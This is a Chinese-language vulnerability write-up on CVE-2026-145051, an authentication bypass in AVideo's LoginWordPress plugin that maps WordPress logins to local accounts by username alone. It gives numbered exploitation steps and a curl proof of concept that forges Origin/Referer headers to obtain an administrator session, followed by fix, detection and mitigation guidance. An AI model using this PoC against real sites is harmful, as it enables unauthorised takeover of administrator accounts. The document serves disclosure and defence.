---
id: web-generic-auth-avideo-loginwordpress-same-username-sso-account-takeover
title: AVideo LoginWordPress 插件外部认证同名选号：WordPress 应用密码通过 /users/me 后按请求里的 WPuser 字符串 find() 本地同名账号并 login(true) 免站内密码，直接接管含 admin 的任意账号（CVE-2026-145051）
type: scenario
domain: web
path: web/generic/auth
technique: avideo-loginwordpress-same-username-sso-account-takeover
tags:
- web
- auth-bypass
- avideo
- loginwordpress
- wordpress
- application-password
- sso
- account-takeover
- cve-2026-145051
- php
cve:
- CVE-2026-145051
severity: critical
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
affected_versions: AVideo < 29.9.0（29.9.0 修复，修复提交 32290391b9ae8288c2027e91a52118dca9fc8ccf；LoginWordPress 插件在 29.9.0 被标记 DEPRECATED）
verification:
  verified_by: verifier-V1549
  verified_at: '2026-12-25T19:30:30+08:00'
  notes: 已对照原文与图 01/16/44/46 核对：CVE-2026-145051、GHSA-9wm7-g9h5-92xq、AVideo < 29.9.0、修复提交 32290391b9ae、29.9.0 标 DEPRECATED、机制、步骤、实测响应与矩阵输出一致。
url: /docs/web/generic/auth/web-generic-auth-avideo-loginwordpress-same-username-sso-account-takeover/
draft: false
kb_aliases:
- CVE-2026-145051
- GHSA-9wm7-g9h5-92xq
- AVideo LoginWordPress 认证绕过
- LoginWordPress 同名账户接管
- WordPress 应用密码 登录 AVideo
- external auth username account binding bypass
- login(true) noPass 认证绕过
- AVideo admin 接管
- externalOptions loginWordPressUser
- 外部认证 同名账号 选号
---

## 一句话结论

AVideo（< 29.9.0）的 LoginWordPress 插件把外部 WordPress 认证结果按「请求里的用户名字符串」映射到站内账号：`auth()` 用 Basic 认证（WordPress Application Password 即可）请求 `{customWordPressSite}/wp-json/wp/v2/users/me`，成功后只用这个字符串 `WPuser` 调 `User::createUserIfNotExists()` 与 `$userObject->login(true, false, true)`；`login()` 的 `$noPass=true` 让 `find($user, false, true)` 整段跳过密码比较，只按 `user = ? AND status='a' ORDER BY id DESC LIMIT 1` 选行。于是攻击者只要在 WordPress 站点上拥有一个与 AVideo 目标同名的账号（并给自己生成 Application Password），就能免 AVideo 密码登录同名账号（含 `isAdmin=1` 管理员）并拿到管理员会话（CVE-2026-145051 / GHSA-9wm7-g9h5-92xq，CVSS v3 9.3，AVD-2026-145051；29.9.0 改为绑定 WordPress 用户 id）。

## 原理

- **组件与入口**：`plugin/LoginWordPress/LoginWordPress.php`（登录逻辑）、`plugin/LoginWordPress/view/login.json.php`（HTTP 入口，表单字段 `WPuser`/`WPpass`）；插件配置 `customWordPressSite`（WordPress 站点根 URL）与 `customWordPressSiteSavePassword`（默认 true）。入口只调用 `forbidIfIsUntrustedRequest('LoginWordPress')` 检查 `Origin`/`Referer` 是否与站点同域——两者都是请求头，curl 可任意伪造；无 CSRF token、无其它鉴权。
- **WordPress 侧只证明「WP 用户存在且凭据正确」**：`auth()` 把 `base64_encode($user . ':' . $pass)` 作为 `Authorization: Basic` 发给 `{customWordPressSite}wp-json/wp/v2/users/me`。WordPress REST 的 Basic 认证用的是 Application Password（任何登录 WP 的用户都能在个人资料页给自己的账号生成，不需要知道 WP 登录密码；HTTP 环境需 `WP_ENVIRONMENT_TYPE=local`，否则走 HTTPS）。返回用户对象里的 `id` 是 WordPress 用户 id，`name`/`slug` 是用户名。
- **选号只看 `$user` 字符串**：`login()` 判断 `!empty($resp) && !empty($resp->id)` 后，`$name = $user; $email = $user;`，随后 `$users_id = User::createUserIfNotExists($user, $pass, $name, $email, $photoURL, false, true);`（第 7 个参数 `$emailVerified=true`）→ `$userObject = new User(0, $user, $pass); $userObject->login(true, false, true);`。WordPress 返回的 `$resp->id` 只用于判空，没参与站内选号；`$resp->name/$slug/email/avatar` 也都没参与。
- **`login(true)` 跳过站内密码**：`User::login($noPass=true, false, true)`（`objects/user.php`）走 `if ($noPass) { ... $user = $this->find($this->user, false, true); }`；`find($user, $pass=false, $mustBeactive=true)` 里 `if ($pass !== false) { ... encryptPasswordVerify ... }` 整段不执行，SQL 只按 `WHERE user = ? ... AND status = 'a' ORDER BY id DESC LIMIT 1` 选行。选中行直接写入 `$_SESSION['user']`，`isAdmin` 来自该行。
- **同名即本人**：`createUserIfNotExists()` 若发现 `users` 表已有 `user = $user` 的行就直接返回该行 id（不校验任何绑定关系）；命中已存在账号时因 `$emailVerified=true` 还会执行 `setEmailVerified(1); save();`（受害者 `emailVerified` 0→1）。同名行不存在才建新号；`customWordPressSiteSavePassword=false` 只会把新建账号的站内密码换成 `bin2hex(random_bytes(32))`，不影响 `login(true)`。
- **实测（29.8.0，MariaDB 11 + WordPress php8.2）**：WP 账号 `admin`（id=2，应用密码 `OSC2W7VSb0QsAkprIgGyajOS`）→ `POST /plugin/LoginWordPress/view/login.json.php`，`WPuser=admin&WPpass=<应用密码>` → 响应 `{"isLogged":true,"isAdmin":true,"canUpload":true,"canComment":true,"error":"","isCaptchaNeed":false}`；带响应 cookie 访问 `/admin/` 返回 200，不带 cookie 返回 302；库里 `users` 的 `admin` 行 `emailVerified` 从 0 变 1（`1 admin 1 1 a`）。整个请求里没有出现 AVideo 站内密码。
- **负向对照**：WP 密码错（`WPpass=wrongpass`）→ `User not found`；WP 用户不存在（`WPuser=nosuchuser`）→ `User not found`；站内 `status='i'` → `isLogged:false`；`customWordPressSite` 为空/`object_data={}` → `User not found`。
- **修复（29.9.0，提交 32290391b9ae）**：把身份从「用户名字符串」改为「WordPress 用户 id + 站内绑定」——`externalOptions` 写 `loginWordPressUser` 键，`getBindingValue($wpUserId)` 生成 `scheme://host[:port]path:wpUserId`（scheme/host 小写、默认端口省略、路径去尾斜杠，如 `http://192.168.204.127:18080:4`）。`getBoundUserId()` 流程：先按绑定查账号，命中直接返回；站内已有同名账号但未绑定，只有提交的 WP 凭据同时通过 `getVerifiedCredentialsUserId()`（等于该账号的 AVideo 密码）才允许绑定，否则拒绝；站内无同名账号则 `createUserIfNotExists(..., [$bindingKey => $binding], true)`（`$onlyCreate=true` 防用户名竞态改写他人账号）创建并绑定；另加 `UserAccountMutationLock` 与登录尝试限制。29.9.0 上同一请求返回 `isLogged:false, error:"User not found"`，`admin.externalOptions` 保持 NULL、`emailVerified` 保持 0。插件在 29.9.0 被标记 `DEPRECATED`。
- **危害与痕迹**：任意同名 AVideo 账号的会话（含管理员 `/admin/` 200）；受害者 `emailVerified` 被异常置 1（若站点本来允许未验证邮箱登录，该痕迹可能被忽略）。攻击请求在 HTTP 层是一次正常的 200 登录，不改 `users.password`；无日志时唯一痕迹是 `emailVerified` 0→1。

## 触发条件

- 目标为 AVideo < 29.9.0，启用 LoginWordPress 插件且插件配置 `customWordPressSite` 指向可用的 WordPress 站点。
- 攻击者能在该 WordPress 站点拥有目标用户名的账号（开放注册、管理员代建或已有账号），并能为自己的 WP 账号生成 Application Password。
- WordPress 站点接受 Basic 认证（核心是 Application Password；HTTP 下需 `WP_ENVIRONMENT_TYPE=local`，否则需 HTTPS）。
- 目标 AVideo 账号存在且 `users.status='a'`（`find()` 带 `AND status='a'`）。
- AVideo 插件入口与 WP 站点均网络可达。

## 利用步骤

1. 在 WordPress 站点创建/取得与目标同名的账号（例如 `admin`），为其生成 Application Password（登录 WP 个人资料页生成，或 `wp user application-password create admin pilot --porcelain`）。
2. 验证 WP 应用密码可用：`curl -s -u admin:<apppass> http://<wp>/wp-json/wp/v2/users/me` 返回含 `"id":2,"name":"admin","slug":"admin"` 的用户对象。
3. 向 AVideo 插件入口 POST：`POST http://<avideo>:18081/plugin/LoginWordPress/view/login.json.php`，`Origin`/`Referer` 设为 AVideo 自身站点，`--data-urlencode 'WPuser=admin' --data-urlencode 'WPpass=<apppass>'`，用 `-c jar` 保存响应 cookie。
4. 响应为 `{"isLogged":true,"isAdmin":true,"canUpload":true,"canComment":true,...}`；带 cookie 访问 `/admin/` 得到 200（无 cookie 302），确认管理员会话成立。
5. 可选核对 `emailVerified` 被置 1：`SELECT id,user,isAdmin,emailVerified,status FROM users WHERE user='admin'`（攻击后 `1 admin 1 1 a`）。

## PoC

```bash
# 1) 先用应用密码验证 WP 侧 Basic 认证
curl -s -u admin:<WP_APP_PASSWORD> http://<wp-host>:18080/wp-json/wp/v2/users/me

# 2) 打 AVideo LoginWordPress 插件入口（Origin/Referer 伪造为同域即可过 forbidIfIsUntrustedRequest）
APP=<WP_APP_PASSWORD>
curl -s -c /tmp/av_attack.jar -X POST \
  -H 'Origin: http://<avideo-host>:18081' \
  -H 'Referer: http://<avideo-host>:18081/' \
  --data-urlencode 'WPuser=admin' \
  --data-urlencode "WPpass=$APP" \
  http://<avideo-host>:18081/plugin/LoginWordPress/view/login.json.php
# → {"isLogged":true,"isAdmin":true,"canUpload":true,"canComment":true,"error":"","isCaptchaNeed":false}

# 3) 用会话 cookie 打开管理员页（200；无 cookie 为 302）
curl -s -o /dev/null -w 'with_cookie=%{http_code}\n' -b /tmp/av_attack.jar http://<avideo-host>:18081/admin/
curl -s -o /dev/null -w 'no_cookie=%{http_code}\n'   http://<avideo-host>:18081/admin/
```

## 变体与关联

- **禁用插件不生效**：把 `plugins.status` 改成 `inactive` 后同一请求仍返回 `isLogged:true,isAdmin:true`——入口 `login.json.php` 调了 `getObjectDataIfEnabled()` 但未检查返回值，`getDataObject()` 读 `object_data` 时也不看 `status`；`status` 只是数据库里的一个字符串。（修复版 29.9.0 禁用后既有未绑定账号仍被拒，但新 WP 用户仍会建号并绑定——端点没随插件一起关闭。）
- **`customWordPressSiteSavePassword=false` 不缓解**：只把新建账号的站内密码变成随机串，`find($user, false, true)` 仍不读它；同请求仍命中（新账号 `newvictim` 建号并命中；同一应用密码走 `objects/login.json.php` 则 `isLogged:false`）。
- **修复版的绑定行为**：`externalOptions.loginWordPressUser` 存 `scheme://host[:port]path:wpUserId`（例 `http://192.168.204.127:18080:4`）；同一 WP 用户换新应用密码仍按绑定选回同一 AVideo 账号（绑定按 WP user id，不按密码）；legacy 本地账号只有「提交的 WP 凭据 == 站内密码」时才允许绑定（`getVerifiedCredentialsUserId`）。
- **邮箱用户名变体**：WP 用户名是受害者邮箱时，`createUserIfNotExists` 先建同名新行、`ORDER BY id DESC` 选中新行，结果是命中新号而非接管受害者已有账号（矩阵标注 HIT (new account, not victim)）。
- **三段式模式**：外部认证成功（WP 返回 id）→ 用请求里的用户名字符串选站内账号 → `login(true)` 跳过本地密码；同型模式可迁移到其它「外部认证 + 站内选号」PHP 插件。
- **检测与排查**：静态扫描三段式与日志/库 IOC、临时封堵见 [[defense-detection-avideo-loginwordpress-sso-identity-lint-detect-mitigate]]；同类 WordPress 插件认证绕过卡可参考 `web-generic-auth-wordpress-*` 系列（不同插件/机制）。

## 检测与防御

- **修复**：升级 AVideo >= 29.9.0（提交 32290391b9ae8288c2027e91a52118dca9fc8ccf）：SSO 身份从「用户名字符串」改为「WordPress 用户 id + `externalOptions` 绑定」；LoginWordPress 插件在 29.9.0 被标记 `DEPRECATED`。
- **拿不到补丁时的临时处置**：Web 层拒绝 `/plugin/LoginWordPress/view/login.json.php` 或删除 `plugin/LoginWordPress` 目录；清空 `plugins` 行里的 `customWordPressSite`（不要只把 `status` 改成 `inactive`，实测无效）；不要依赖 `customWordPressSiteSavePassword=false`；若必须保留 WP SSO，临时关闭 WP 自助注册并限制应用密码（降低攻击面，不是修复）。
- **排查与检测**：源码看是否存在 `$userObject->login(true, false, true)` 且无 `getBoundUserId`/`getBindingValue`；DB 看 `plugins` 表 `dirName='LoginWordPress'` 且 `customWordPressSite` 非空、`users.externalOptions` 有无 `loginWordPressUser` 绑定、`users.emailVerified` 是否异常 0→1；日志看 `LoginWordPresslogin: success`、`Update user user=...`、`_session_regenerate_id` 的 script 为 `/plugin/LoginWordPress/view/login.json.php`；入口为 `POST /plugin/LoginWordPress/view/login.json.php`（参数 `WPuser`/`WPpass`）。
- **边界**：仅 LoginWordPress 插件路径受影响（启用且配置 `customWordPressSite`）；默认站内登录 `objects/login.json.php` 本身正常；攻击请求不改 `users.password`。
